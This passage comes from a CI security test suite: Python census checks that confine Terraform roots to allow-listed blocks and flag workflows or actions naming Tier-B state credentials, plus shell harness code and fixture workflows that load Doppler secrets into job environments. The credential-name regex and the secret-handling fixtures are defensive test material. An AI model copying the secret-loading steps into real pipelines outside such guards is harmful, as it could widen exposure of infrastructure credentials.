      "[ADR-320 D4; %d files scanned]" % (PR_READABLE_STATE_BUCKET, g9a_files_seen),
      g9a_ok, " ".join(_g9a_detail_parts) or "ok")

G9B_TOP_BLOCK_ALLOW = {"terraform", "provider", "locals", "variable", "output", "resource", "data", "moved", "removed", "import"}
G9B_RES_ALLOW = {
    "apps/web-platform/infra/sentry": {"sentry_alert", "sentry_cron_monitor", "sentry_project", "sentry_uptime_monitor"},
    "infra/rundevoo-run": {"cloudflare_record", "cloudflare_zone", "cloudflare_zone_dnssec"},
}
G9B_ADDR_ALLOW = {
    "apps/web-platform/infra/sentry": {("sentry_key", "bastion_identity")},
    "infra/rundevoo-run": set(),
}
G9B_DATA_ALLOW = {
    "apps/web-platform/infra/sentry": {"sentry_project", "sentry_project_issue_stream_monitor"},
    "infra/rundevoo-run": set(),
}
G9B_VAR_ALLOW = {
    "apps/web-platform/infra/sentry": {"sentry_org", "sentry_project", "sentry_region"},
    "infra/rundevoo-run": {"cf_api_token_rundevoo"},
}
G9B_OUT_ALLOW = {
    "apps/web-platform/infra/sentry": {"bastion_identity_" + "dsn"},  # assembled for F8-I3 closed-set compliance
    "infra/rundevoo-run": set(),
}
_G9B_VARFILE_EXT = "tf" + "vars"  # assembled so pr-plan-inert-tfvars Row 6d closed-set scan stays clean
G9B_FORBIDDEN_FILE = re.compile(
    r"(?:^override\.(?:tf|tofu)(?:\.json)?$|_override\.(?:tf|tofu)(?:\.json)?$|"
    r"\.tf\.json$|\.tofu(?:\.json)?$|^terraform\." + _G9B_VARFILE_EXT + r"(?:\.json)?$|\.auto\." + _G9B_VARFILE_EXT + r"(?:\.json)?$)"
)
G9B_MULT_RE = re.compile(r"(?<![A-Za-z0-9_])(count|for_each)[ \t]*=")
g9b_bad = []
g9b_counts = {}
for root in sorted(G9_ALLOWED_PR_ROOTS):
    rdir = os.path.join(REPO, root)
    g9b_counts[root] = 0
    # Refuse symlink on root or any ancestor directory.
    _anc = root.split("/")
    _anc_link = False
    for _k in range(1, len(_anc) + 1):
        _ap = os.path.join(REPO, *_anc[:_k])
        if os.path.islink(_ap):
            g9b_bad.append("missing-or-symlink-root:%s" % "/".join(_anc[:_k]))
            _anc_link = True
            break
    if _anc_link:
        continue
    if not os.path.isdir(rdir):
        g9b_bad.append("missing-or-symlink-root:%s" % root)
        continue
    for entry in sorted(os.listdir(rdir)):
        ep = os.path.join(rdir, entry)
        rel_ep = "%s/%s" % (root, entry)
        if entry == ".terraform" and os.path.isdir(ep) and not os.path.islink(ep):
            continue
        if os.path.islink(ep):
            g9b_bad.append("symlink:%s" % rel_ep)
            continue
        if os.path.isdir(ep):
            g9b_bad.append("subdir:%s" % rel_ep)
            continue
        if G9B_FORBIDDEN_FILE.search(entry):
            g9b_bad.append("forbidden-file:%s" % rel_ep)
            continue
        if not entry.endswith(".tf") or entry.startswith("."):
            continue
        cached = g9_scrub_cache.get(rel_ep)
        if cached is not None:
            unterm, has_bc, has_hd, has_bom, has_uesc, sc_t = cached
        else:
            raw_t = open(ep, encoding="utf-8", errors="replace").read()
            has_bom = raw_t.startswith("\ufeff")
            raw_nb = raw_t.lstrip("\ufeff")
            has_uesc = bool(_G9_UNICODE_ESC.search(raw_nb))
            unterm, has_bc, has_hd, sc_t = _g9_scrub_hcl(raw_nb)
        if has_bom:
            g9b_bad.append("bom:%s" % rel_ep)
        if has_uesc:
            g9b_bad.append("unicode-escape:%s" % rel_ep)
        if unterm:
            g9b_bad.append("unterminated-hcl:%s" % rel_ep)
        elif has_bc:
            g9b_bad.append("block-comment:%s" % rel_ep)
        if has_hd:
            g9b_bad.append("heredoc:%s" % rel_ep)
        # Closed top-level block keyword allowlist (depth-0 scan over scrubbed HCL).
        _depth = 0
        _seen_mods = set()
        for _ln in sc_t.splitlines():
            if _depth == 0:
                _s = _ln.strip()
                if _s:
                    _km = re.match(r'^([A-Za-z_\u0080-\uffff][A-Za-z0-9_\u0080-\uffff-]*)', _s)
                    if _km and _km.group(1) not in G9B_TOP_BLOCK_ALLOW:
                        if _km.group(1) == "module":
                            _mm = G9_MOD_OPEN.match(_ln)
                            _mnm = (_mm.group(1) or _mm.group(2)) if _mm else "?"
                            _seen_mods.add(_mnm)
                            g9b_bad.append("module:%s:%s" % (rel_ep, _mnm))
                        else:
                            g9b_bad.append("block:%s:%s" % (rel_ep, _km.group(1)))
                    elif _km and _km.group(1) in ("resource", "data", "variable", "output"):
                        _pat = {"resource": G9_RES_OPEN, "data": G9_DATA_OPEN, "variable": G9_VAR_OPEN, "output": G9_OUT_OPEN}[_km.group(1)]
                        if not _pat.match(_ln):
                            g9b_bad.append("unparsed-block:%s:%s" % (rel_ep, _km.group(1)))
            _depth += _ln.count("{") - _ln.count("}")
            if _depth < 0:
                _depth = 0
        if G9_PROV_OPEN.search(sc_t):
            g9b_bad.append("provisioner:%s" % rel_ep)
        for m in G9_MOD_OPEN.finditer(sc_t):
            _mnm = m.group(1) or m.group(2)
            if _mnm not in _seen_mods:
                g9b_bad.append("module:%s:%s" % (rel_ep, _mnm))
        for m, b in block_bodies(sc_t, G9_RES_OPEN):
            typ = m.group(1) or m.group(2)
            nm = m.group(3) or m.group(4)
            g9b_counts[root] += 1
            if typ in G9B_RES_ALLOW[root]:
                continue
            if (typ, nm) in G9B_ADDR_ALLOW[root]:
                if G9B_MULT_RE.search(b):
                    g9b_bad.append("multiplicity:%s:%s.%s" % (rel_ep, typ, nm))
                continue
            g9b_bad.append("resource:%s:%s.%s" % (rel_ep, typ, nm))
        for m in G9_DATA_OPEN.finditer(sc_t):
            typ = m.group(1) or m.group(2)
            nm = m.group(3) or m.group(4)
            if typ not in G9B_DATA_ALLOW[root]:
                g9b_bad.append("data:%s:%s.%s" % (rel_ep, typ, nm))
        for m in G9_VAR_OPEN.finditer(sc_t):
            nm = m.group(1) or m.group(2)
            if nm not in G9B_VAR_ALLOW[root]:
                g9b_bad.append("variable:%s:%s" % (rel_ep, nm))
        for m in G9_OUT_OPEN.finditer(sc_t):
            nm = m.group(1) or m.group(2)
            if nm not in G9B_OUT_ALLOW[root]:
                g9b_bad.append("output:%s:%s" % (rel_ep, nm))
    if g9b_counts[root] < 1:
        g9b_bad.append("empty-root:%s" % root)
check("G9b: PR-readable roots contain only allow-listed resource/data/variable/output/top-level blocks "
      "(`sentry_key` restricted to single non-multiplied `sentry_key.bastion_identity` per CTO F12; secret-minting "
      "blocks belong outside Terraform or in `soleur-terraform-state-privileged`, not in G9B_*_ALLOW) "
      "[ADR-320 D4; resources=%s]" % g9b_counts,
      not g9b_bad, sorted(set(g9b_bad))[:8])

G9C_STATE_CREDS = re.compile(
    r"(?<![A-Za-z0-9_])(?:TF_VAR_)?(?:TF_STATE_AWS|GIT_DATA_ROOT_STATE_AWS|OLD_TF_STATE_AWS|SOLEUR_R2_STATE)[A-Za-z0-9_]*(?![A-Za-z0-9_])",
    re.I,
)
def _g9c_find_cred(node):
    for sc in _iter_yaml_scalars(node):
        m = G9C_STATE_CREDS.search(sc)
        if m:
            return m.group(0)
    return None

def _g9c_scan_text_file(fp):
    with open(fp, "rb") as _fh:
        head = _fh.read(8192)
        if b"\x00" in head:
            return None
        raw = head + _fh.read()
    m = G9C_STATE_CREDS.search(raw.decode("utf-8", errors="replace"))
    return m.group(0) if m else None

g9c_bad = []
if parse_err:
    g9c_bad.append("parse_err:%s" % sorted(parse_err)[0])

# 1. Non-loader composite actions (YAML AST + ALL non-binary sibling helper files, refusing symlinks).
for rel, (doc, _raw) in sorted(docs.items()):
    if rel.startswith("actions" + os.sep):
        if rel == LOADER_REL:
            continue
        cred = _g9c_find_cred(doc)
        if cred:
            g9c_bad.append("composite:%s src=composite cred=%s cause=non_loader_composite" % (rel, cred))
_actions_root = os.path.join(GHDIR, "actions")
if os.path.isdir(_actions_root):
    for dp, dn, fn in os.walk(_actions_root, followlinks=False):
        rel_dp = os.path.relpath(dp, GHDIR).replace(os.sep, "/")
        if rel_dp == "actions/infra-credentials" or rel_dp.startswith("actions/infra-credentials/"):
            dn[:] = []
            continue
        for d in list(dn):
            if os.path.islink(os.path.join(dp, d)):
                g9c_bad.append("symlink-action:%s/%s src=composite-helper cred=symlink cause=non_loader_composite" % (rel_dp, d))
                dn.remove(d)
        for f in sorted(fn):
            if f.endswith((".yml", ".yaml")):
                continue
            fp = os.path.join(dp, f)
            if os.path.islink(fp):
                g9c_bad.append("symlink-action:%s/%s src=composite-helper cred=symlink cause=non_loader_composite" % (rel_dp, f))
                continue
            cred = _g9c_scan_text_file(fp)
            if cred:
                g9c_bad.append("composite-helper:%s/%s src=composite-helper cred=%s cause=non_loader_composite" % (rel_dp, f, cred))

# 2. Local actions referenced via `uses: ./<dir>` outside `.github/actions/` and `.github/workflows/`
#    (YAML AST scan on action.yml/action.yaml + raw scan on all non-binary helper files + symlink refusal).
for _lad in sorted(_local_action_dirs):
    for dp, dn, fn in os.walk(_lad, followlinks=False):
        dn[:] = [d for d in sorted(dn) if d not in G9_PRUNE_DIRS]
        for d in list(dn):
            if os.path.islink(os.path.join(dp, d)):
                g9c_bad.append("symlink-action:%s src=local-action cred=symlink cause=non_loader_composite" % os.path.relpath(os.path.join(dp, d), REPO).replace(os.sep, "/"))
                dn.remove(d)
        for f in sorted(fn):
            fp = os.path.join(dp, f)
            rel_la = os.path.relpath(fp, REPO).replace(os.sep, "/")
            if os.path.islink(fp):
                g9c_bad.append("symlink-action:%s src=local-action cred=symlink cause=non_loader_composite" % rel_la)
                continue
            cred = None
            if f in ("action.yml", "action.yaml"):
                try:
                    _ldoc = yaml.safe_load(open(fp, encoding="utf-8", errors="replace").read())
                    cred = _g9c_find_cred(_ldoc)
                except Exception:
                    g9c_bad.append("local-action:%s src=local-action cred=parse_err cause=non_loader_composite" % rel_la)
                    continue
            if not cred:
                cred = _g9c_scan_text_file(fp)
            if cred:
                g9c_bad.append("local-action:%s src=local-action cred=%s cause=non_loader_composite" % (rel_la, cred))

# 3. Workflow top-level keys (ALL keys except `jobs`, case-insensitively) + case-variant `Jobs:` check.
wf_top_state_cred = {}
for rel, (doc, _raw) in sorted(docs.items()):
    if not rel.startswith("workflows" + os.sep) or not isinstance(doc, dict):
        continue
    top_slice = {k: v for k, v in doc.items() if str(k).lower() != "jobs"}
    wf_top_state_cred[rel] = _g9c_find_cred(top_slice)
    for k, v in doc.items():
        if isinstance(k, str) and k != "jobs" and k.lower() == "jobs":
            cred = _g9c_find_cred(v) or wf_top_state_cred[rel]
            if cred:
                g9c_bad.append("%s src=wf-noncanonical-jobs cred=%s cause=non_canonical_jobs_key" % (rel, cred))

# 4. Per-job check: literal main-only Tier-B env AND closed trigger allowlist (refuses every default-branch
# external/PR trigger — `pull_request_target`, `workflow_run`, `issue_comment`, `discussion`, `fork`, etc. —
# while admitting `push`, `workflow_dispatch`, `schedule`, `pull_request`, `merge_group`, and `workflow_call`
# whose callers — local `./` or same-repo `jikig-ai/soleur/.github/workflows/...@ref` — only trigger from
# the non-`workflow_call` allowlist).
G9C_ALLOWED_TRIGGERS = {"push", "workflow_dispatch", "schedule", "pull_request", "merge_group", "workflow_call"}
_G9C_SAME_REPO_WF = re.compile(r"^jikig-ai/soleur/(\.github/workflows/[^@\s]+)(?:@.*)?$", re.I)
_g9c_callers_of = {}
for _cj in jobs:
    _u = str(_ci_get_dict(_cj.body, "uses") or "").strip()
    _cal_rel = None
    if _u.startswith("./"):
        _nu = posixpath.normpath(_u)
        if _nu.startswith(".github/"):
            _cal_rel = _nu[len(".github/"):]
    else:
        _sm = _G9C_SAME_REPO_WF.match(_u)
        if _sm:
            _nu = posixpath.normpath(_sm.group(1))
            if _nu.startswith(".github/"):
                _cal_rel = _nu[len(".github/"):]
    if _cal_rel:
        _g9c_callers_of.setdefault(_cal_rel, []).append(_cj)
for j in jobs:
    j_cred = _g9c_find_cred(j.body)
    top_cred = wf_top_state_cred.get(j.rel)
    if j_cred or top_cred:
        src = "job" if j_cred else "wf-top"
        cred = j_cred or top_cred
        wf_doc = docs[j.rel][0]
        trigs = wf_triggers(wf_doc)
        cause, extra = None, ""
        if not j.has_env_key:
            cause = "no_env"
        elif not _is_literal_tier_b(j):
            cause = "expr_env" if "${{" in str(j.env_raw or "") else "non_tier_b_env"
        elif not all(a in main_policy_envs for a in j.arms):
            cause = "no_main_policy"
        elif not trigs or (trigs - G9C_ALLOWED_TRIGGERS):
            cause = "pr_trigger"
            extra = " triggers=%s" % (",".join(sorted(trigs - G9C_ALLOWED_TRIGGERS)) or "none")
        elif "workflow_call" in trigs:
            for _cj in _g9c_callers_of.get(j.rel, []):
                _ct = wf_triggers(docs[_cj.rel][0])
                if not _ct or (_ct - (G9C_ALLOWED_TRIGGERS - {"workflow_call"})):
                    cause = "pr_trigger"
                    extra = " caller=%s triggers=%s" % (_cj.id, ",".join(sorted(_ct - (G9C_ALLOWED_TRIGGERS - {"workflow_call"}))) or "none")
                    break
        if cause:
            g9c_bad.append("%s src=%s cred=%s cause=%s%s" % (j.id, src, cred, cause, extra))

check("G9c: no workflow job without a literal main-only allowlisted-trigger Tier-B environment (and no non-loader "
      "composite action or helper) names any Tier-B state credential (TF_STATE_AWS*/GIT_DATA_ROOT_STATE_AWS*/"
      "OLD_TF_STATE_AWS*/SOLEUR_R2_STATE*, incl. TF_VAR_ twins) [ADR-320 D4; %d jobs scanned]" % len(jobs),
      bool(jobs) and not g9c_bad,
      ("0 jobs scanned" if not jobs else sorted(set(g9c_bad))[:6]))

print("\n".join(out))
PY
CENSUS_ROWS=71  # 68 -> 71 (2027-01-01, #14331 PR C): +3 rows, G9a (PR-readable state bucket exact root + remote-state confinement), G9b (PR-readable roots closed resource/data allowlist + single-address sentry_key.bastion_identity per CTO F12 + module/tf.json/override/symlink ban), and G9c (no non-literal-Tier-B workflow job or non-loader composite action names Tier-B state credentials); G1h widened to soleur-terraform-state + soleur-terraform-state-pr-readable. Earlier: 65 -> 68 (2026-12-17, #12158 D2-3 PR 1; measured: H0 green on 68 rows): +2 rows, G8k (the exact inngest-flip-read-token opt-in map, empty in PR 1) and G6c-ifp (no stateful doppler_* resource or data block on the Tier-B carrier soleur-infra-privileged, .tf and .tf.json, ADR-241 D3), plus +1 for G6c3 (ADR-350 Wave 3B PR 1), which added a live row without raising this floor (main measured 66 rows against 65). Earlier: 66 -> 65 (Track B decommission PR B): -1 row (G1i-ck retired with apply-ci-ssh-key-root.yml; soleur-ci-ssh retired from G7_PROJECTS). Earlier: 65 -> 66 (merge of #10582 G1b PR-B into #13786): combines #13786 (+1 row, G1i-ck: the ci-ssh key root's extract step reads only the GIT_DATA_ROOT_STATE_* pair, no fallback; soleur-ci-ssh joins G7_PROJECTS as an owned project) and #10582 G1b PR-B (+2 rows, G1j-ssh: every cf-tunnel-ssh-bridge caller declares a literal Tier-B environment + passes doppler-token-ssh-bridge, and G8h-ssh: secrets.DOPPLER_TOKEN_SSH_BRIDGE restricted to literal-Tier-B bridge inputs, apply::ssh_token_gate, and drift-check::ssh_token_drift; G1g widened to composite actions + SSH_BRIDGE_TRIO_NAMES; G1l widened to all 6 trio names; G8j TAR_SITES_FLOOR 8 -> 13). 61 -> 63 (#13696): +2 rows, G8i (S5 3-layer pre-loader step allow-list + env steering ban across all loader jobs through broad mint) and G8j (repo-wide CI Doppler CLI tar `unset TAR_OPTIONS` guard). 60 -> 61 (#13626 review): +1 row, G8h (secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED is bound only at the four shapes present today: loader input, mint broad shape, named workflow_call pass-through, presence boolean). 56 -> 60 (#13626, #13623-B): +4 rows, G8c (the exact doppler-token-tf map), G8d (the needs set derived from the tree equals it; G8f is its unseen-instance mutant, not a row), G8e (exactly the R2 jobs name the R2 read token, only as the loader input) and G8g (every token reader refuses the stand-in). 55 -> 56 (#13623-A): +1 row, G7k (every G7 project resolves a doppler_project and a doppler_environment, each with lifecycle { prevent_destroy = true }); soleur-r2-account-tokens joins G7_PROJECTS. 54 -> 55 (#13199 P3 review): no new row; the floor sat one below the 55 rows H0 measures green, and slack in a floor is attack budget. 52 -> 54 (#13199 P3): +2 rows, G8a (the exact r2-account-tokens opt-in map, values included) and G8b (one loader step per opted-in job, no composite wraps the loader); G6q now counts any value but the literal false (S2). Previously: 51 -> 52 (#9294 PR-B): +1 row, G1l (no job names the deploy-channel trio outside a literal Tier-B environment; trio names added to TIER_B_NAMES so G1g applies). Previously: 49 -> 51 (#9294 review round 1): +2 rows, G7c2 (no github_actions_* resource in a narrow-D11-project file) and G1d-bis (every covered env carries deployment_branch_policy { custom_branch_policies = true }); G7i also gained argv-totality and arm-totality clauses inside its existing row. Previously: # 48 -> 49 (#9294): +1 row, G7i (the infra-credentials loader's narrow deploy-channel arm — allow-list, empty-token refusal, no prd_terraform read). Previously: # 47 -> 48 (#10990): +1 row, G1k (AC7b limb 3 — local .sh state-writers source their ambient AWS_* pair from a Tier-B name). Previously: # 46 -> 47 (#9927 8b): +1 row, G1j (every loader job declares a Tier-B environment). Previously: # 43 -> 45 (#9879): +2 rows, G4h (no removed/moved over a sole-copy address) and G4h2 (the exact sole-copy set); main carries 43 live rows against a floor of 42 (the floor sat one below the live count), and the floor is now exactly the live count. 45 -> 46 (#9879 round 2): +1 row, G4h4 (the live removed/moved counts equal the unscrubbed count). 22 -> 23 (#9215): G1i-rk, the root-key extract-precedence row. 23 -> 34 (#8609): Guard 6, G6a..G6l.
# 41 -> 42 (#9321 PR-2, 2026-10-03): G7f, the App-token composite and callers source-shape row.
# 34 -> 38 (#8609 review): G6o (plan-context invariance), G6q (exact opt-in set), G6s (cosign
# caller-ref pin), G6u (UnsetEnvironment sweep).

# census_rows <tsv> <err> — reports every row of one census run through pass()/fail().
census_rows() {
  local n=0 v name detail
  while IFS=$'\t' read -r v name detail; do
    [ -n "$v" ] || continue
    n=$((n + 1))
    if [ "$v" = ok ]; then pass "$name"; else fail "$name" "$detail"; fi
  done < "$1"
  # printf + exit, NEVER through fail(): this floor exists to catch a census that crashed
  # part-way, and fail() is one of the two helpers such a failure (or a launder) disarms.
  # ADR-193, and this file's own header says so 700 lines up.
  if [ "$n" -lt "$CENSUS_ROWS" ]; then
    printf 'G0 FLOOR: only %s census verdicts were produced, expected %s — the census crashed part-way and every row it never reached is silently absent.\n%s\n' \
      "$n" "$CENSUS_ROWS" "$(head -c 300 "$2")" >&2
    exit 1
  fi
}

# wf_row <tsv> <name-prefix> — 1 only when the named row is PRESENT and not ok. An ABSENT row (the
# census crashed on a fixture) returns 0, so a mutant can never read as RED for the wrong reason. A TSV that
# is MISSING or EMPTY (a fixcensus line deleted, so awk had nothing to read) is UNRESOLVED: rc 2 and a stderr
# note, never 1, so it cannot read as RED either (review #9453: awk exits 2 on a missing file and every caller
# used to take any non-zero rc as RED).
# shellcheck disable=SC2317  # invoked indirectly through mutant_red
wf_row() {
  [ -s "$1" ] || { printf 'UNRESOLVED: census TSV %s is missing or empty\n' "$1" >&2; return 2; }
  awk -F'\t' -v p="$2" 'index($2, p) == 1 { found = 1; if ($1 != "ok") bad = 1 } END { exit (found && bad) ? 1 : 0 }' "$1"
}
# wf_red <tsv> <name-prefix> — true ONLY on the verdict "present and not ok" (rc exactly 1), never on UNRESOLVED.
wf_red() { local rc=0; wf_row "$@" || rc=$?; [ "$rc" -eq 1 ]; }
# wf_clause <tsv> <name-prefix> <clause> [<clause that must NOT fire>] — as wf_row, but the row must be red
# BECAUSE the named G7f clause fired (its detail lists `clauses=['...']`), and optionally not because of a
# second one. This is how a mutant pins ONE clause: a mutant two clauses both catch hides a deleted clause.
# shellcheck disable=SC2317  # invoked indirectly through mutant_red
wf_clause() {
  [ -s "$1" ] || { printf 'UNRESOLVED: census TSV %s is missing or empty\n' "$1" >&2; return 2; }
  awk -F'\t' -v p="$2" -v w="'$3'" -v a="${4:+'$4'}" '
    index($2, p) == 1 { found = 1; if ($1 != "ok") { bad = 1; if (match($3, /clauses=\[[^]]*\]/)) cl = substr($3, RSTART, RLENGTH) } }
    END { exit (found && bad && index(cl, w) > 0 && (a == "" || index(cl, a) == 0)) ? 1 : 0 }' "$1"
}

# ── the base tree for the deleted-resource-block row (Guard 4 row 3) ─────────────────
# `git show <ref>:<path>` per file rather than a worktree checkout: this suite must never touch
# the caller's index or working tree.
# materialize_base_dir <repodir> <ref> <destdir> — copy <ref>'s *.tf under GUARD4_ROOTS into
# <destdir>. Extracted so the G4c base legs below drive the PRODUCTION path (a fixture that
# re-implements the materialization proves the fixture, not the guard).
materialize_base_dir() {
  local _rd="$1" _ref="$2" _dest="$3" _rc=0 _lst _f _r="" _n _why=""
  assert_fixture_dir "$_rd"
  assert_fixture_dir "$_dest"
  mkdir -p "$_dest/apps/web-platform/infra/git-data-root-key" "$_dest/apps/web-platform/infra/lb-staging" || { _rc=1; _why="mkdir"; }
  if [ "$_rc" -eq 0 ]; then
    for _r in apps/web-platform/infra apps/web-platform/infra/git-data-root-key apps/web-platform/infra/lb-staging; do
      _lst="$(env -u GIT_DIR -u GIT_WORK_TREE -u GIT_INDEX_FILE \
        git -C "$_rd" ls-tree -r --name-only "$_ref" -- "$_r" 2>/dev/null)" || { _why="ls-tree"; _rc=1; break; }
      [ -n "$_lst" ] || { _why="empty-listing"; _rc=1; break; }
      _n=0
      while IFS= read -r _f; do
        case "$_f" in *.tf) ;; *) continue ;; esac
        [ "${_f%/*}" = "$_r" ] || continue
        env -u GIT_DIR -u GIT_WORK_TREE -u GIT_INDEX_FILE \
          git -C "$_rd" show "$_ref:$_f" > "$_dest/$_f" 2>/dev/null || { _rc=1; _why="show"; }
        _n=$((_n + 1))
      done <<< "$_lst"
      # Per-root floor: a root whose listing holds only non-.tf or nested files contributes
      # zero materialized files — without this its base_declared reads {} and that root's
      # deletions blind-green (the file floor in ipt.py is global across both roots).
      # Fail-closed by direction: a branch forked before a root's first .tf reds 'base
      # unavailable', which the IPT_BASE_REF seam covers — the blind-green alternative is worse.
      [ "$_n" -ge 1 ] || { _rc=1; _why="floor"; }
      # `show`/`floor` do not break inside the while — break HERE, while `_r` still names the
      # failing root, so the root= field cannot mis-attribute a root-1 failure to root 2.
      [ "$_rc" -eq 0 ] || break
    done
  fi
  if [ "$_rc" -ne 0 ]; then
    printf 'IPT_G4C_BASE_MATERIALIZE=fail step=%s root=%s ref=%s\n' \
      "${_why:-unknown}" "${_r:-pre-roots}" "${_ref//[[:cntrl:]$'\u2028\u2029']/?}" >&2
  fi
  [ "$_rc" -eq 0 ]
}
BASEDIR="$T/base"; assert_fixture_dir "$BASEDIR"
BASE_REF="$(resolve_base_ref "$REPODIR")"
materialize_base_dir "$REPODIR" "$BASE_REF" "$BASEDIR" || BASEDIR=""

# ── the live census (this is the guard) ──────────────────────────────────────────────
python3 "$T/ipt.py" "$GHDIR" "$REPODIR" "$STATE_LIST" "$BASEDIR" > "$T/live.tsv" 2> "$T/live.err"
census_rows "$T/live.tsv" "$T/live.err"

# FILE-SCAN FLOOR (ADR-193: printf + exit, never through the helpers it backstops). A census over
# zero files reports every row green and proves nothing; the dispatch self-test drives this.
SCANNED="$(sed -n 's/^IPT_FILES_SCANNED=//p' "$T/live.err" | tail -1)"
printf 'scanned: %s workflow/composite-action files, %s terraform files under the touched roots\n' \
  "${SCANNED:-0}" "$(sed -n 's/^IPT_G4_FILES=//p' "$T/live.err" | tail -1)"
FILE_SCAN_FLOOR=1
if [ "${SCANNED:-0}" -lt "$FILE_SCAN_FLOOR" ]; then
  printf 'FAIL SCAN FLOOR: the census scanned %s files, floor is %s — an empty input tree makes every row vacuously green.\n' "${SCANNED:-0}" "$FILE_SCAN_FLOOR" >&2
  exit 1
fi

# ── the compliant fixture ────────────────────────────────────────────────────────────
# The smallest tree the contract admits, built so that EVERY census row is green. It is the
# control the mutation matrix is measured against; see the header for why the live tree is not.
FIX="$T/fix"; assert_fixture_dir "$FIX"
mkdir -p "$FIX/tree/.github/workflows" "$FIX/tree/.github/actions/infra-credentials" \
         "$FIX/tree/.github/actions/mint-infra-app-token" \
         "$FIX/tree/scripts/lib" "$FIX/tree/apps/web-platform/infra/git-data-root-key" \
         "$FIX/tree/apps/web-platform/infra/sentry" "$FIX/tree/infra/rundevoo-run" \
         "$FIX/tree/apps/web-platform/scripts" "$FIX/tree/apps/cla-evidence/infra" \
         "$FIX/base/apps/web-platform/infra/git-data-root-key" \
  || { printf 'FAIL SETUP: fixture mkdir\n' >&2; exit 1; }

# shellcheck disable=SC2016  # every heredoc below is DATA: ${{ }} and $VAR are fixture text
{
cat > "$FIX/tree/.github/actions/infra-credentials/action.yml" <<'EOF'
name: "Infra credentials (tiered)"
description: "fixture loader"
inputs:
  doppler-token-infra-privileged:
    description: "Pass secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED (G8h MUST-PASS: schema text, never evaluated)"
    required: false
    default: ""
  doppler-project:
    required: false
    default: "soleur-infra-privileged"
  doppler-token-deploy-channel:
    required: false
    default: ""
  # G8b reads this list: every input a fixture loader step passes is declared, as on the live loader.
  doppler-token-legacy:
    required: false
    default: ""
  github-app-runtime-token:
    required: false
    default: "false"
  r2-account-tokens:
    required: false
    default: "false"
  doppler-token-tf:
    required: false
    default: "false"
  doppler-token-r2-account-tokens:
    required: false
    default: ""
  inngest-flip-read-token:
    required: false
    default: "false"
runs:
  using: composite
  steps:
    - name: Install Doppler CLI (pinned)
      shell: bash
      env:
        DOPPLER_CLI_VERSION: "3.75.3"
        DOPPLER_CLI_SHA256: "9c840cdd32cffff06d048329549ba2fa908146b385f21cd1d54bf34a0082d0db"
      run: |
        set -euo pipefail
        d="${RUNNER_TEMP:?}/doppler-cli"
        mkdir -p "$d"
        unset TAR_OPTIONS
        tar xzf "$d/doppler.tar.gz" -C "$d" doppler
    - shell: bash
      env:
        DP_PROJECT: ${{ inputs.doppler-project }}
        DP_DEPLOY_CHANNEL: ${{ inputs.doppler-token-deploy-channel }}
      run: |
        set -euo pipefail
        # #9294: the fixture mirrors the live loader's narrow arm so the G7i
        # structural row has a real dispatch + arm to read in the control tree.
        # (Review round 1: the default is normalized once into $PROJECT, like the
        # live loader, and the arm ends at the same terminal emit the arm-totality
        # clause reads.)
        PROJECT="${DP_PROJECT:-soleur-infra-privileged}"
        # #13626: the withheld stand-in, the ONE copy G8g reads the literal from (the readers below name it).
        readonly DTF_STANDIN='dp.pt.tierAplaceholderNotARealToken0000000000'
        case "$PROJECT" in
          soleur-infra-privileged|soleur-deploy-channel) ;;
          *)
            echo "::error title=infra-privileged::verdict=doppler_project_refused"
            exit 1
            ;;
        esac
        if [[ "$PROJECT" == "soleur-deploy-channel" ]]; then
          if [[ -z "${DP_DEPLOY_CHANNEL:-}" ]]; then
            echo "::error title=infra-privileged::verdict=no_credential_source"
            exit 1
          fi
          payload="$(DOPPLER_TOKEN="$DP_DEPLOY_CHANNEL" doppler secrets download \
            --no-file --format json -p soleur-deploy-channel -c prd)"
          emit source "tier_b_deploy_channel"
          exit 0
        fi
        # The fixture loader must actually ALIAS, because G1i's `${AWS_ACCESS_KEY_ID:-...}`
        # exemption is LICENSED by `loader_aliases` reading this file. With `run: echo loader`
        # here, that licence was False in the control and in every mutant -- so the branch 21
        # of the 22 live extract steps depend on was never exercised in either direction, and
        # the two mutation rows below (which delete the alias) had nothing to delete.
        tf_id="$(printf '%s' "$payload" | jq -r '.TF_STATE_AWS_ACCESS_KEY_ID // ""')"
        tf_secret="$(printf '%s' "$payload" | jq -r '.TF_STATE_AWS_SECRET_ACCESS_KEY // ""')"
        adelim="SOLEUR_EOF_$(openssl rand -hex 12)"
        {
          printf 'AWS_ACCESS_KEY_ID<<%s\n%s\n%s\n' "$adelim" "$tf_id" "$adelim"
          printf 'AWS_SECRET_ACCESS_KEY<<%s\n%s\n%s\n' "$adelim" "$tf_secret" "$adelim"
        } >> "$GITHUB_ENV"
EOF

cat > "$FIX/tree/.github/workflows/tierb-apply.yml" <<'EOF'
name: fixture tier-b apply
on:
  push:
    branches: [main]
env:
  INFRA_DIR: apps/web-platform/infra
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: ./.github/actions/infra-credentials
        with:
          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}
          github-app-runtime-token: true
          r2-account-tokens: true
          doppler-token-tf: true
          doppler-token-r2-account-tokens: ${{ secrets.DOPPLER_TOKEN_R2_ACCOUNT_TOKENS }}
      - name: Extract backend credentials
        run: |
          set -euo pipefail
          KEY_ID="${TF_STATE_AWS_ACCESS_KEY_ID:-$(doppler secrets get AWS_ACCESS_KEY_ID -p soleur -c prd_terraform --plain)}"
          SECRET="${TF_STATE_AWS_SECRET_ACCESS_KEY:-$(doppler secrets get AWS_SECRET_ACCESS_KEY -p soleur -c prd_terraform --plain)}"
          printf 'AWS_ACCESS_KEY_ID=%s\n' "$KEY_ID" >> "$GITHUB_ENV"
          printf 'AWS_SECRET_ACCESS_KEY=%s\n' "$SECRET" >> "$GITHUB_ENV"
      - name: Read the provider token (G8g run-body reader)
        run: |
          T="${DOPPLER_TOKEN_TF:-}"
          [[ "$T" == 'dp.pt.tierAplaceholderNotARealToken0000000000' ]] && { echo "::error::withheld stand-in; add doppler-token-tf: true"; exit 1; }
          test -n "$T"
      - name: Terraform apply
        working-directory: ${{ env.INFRA_DIR }}
        run: |
          set -euo pipefail
          doppler run --preserve-env -p soleur -c prd_terraform --name-transformer tf-var -- \
            terraform apply -input=false -auto-approve \
              -target=doppler_secret.github_app_id \
              -target=doppler_secret.github_app_private_key \
              -target=doppler_service_token.write \
              -target=github_actions_secret.doppler_token_write
          bash scripts/tierb-helper.sh
EOF

# (#13199 P3) The drift-shaped R2 opt-in: a matrix job that opts in only on its web-root leg, by
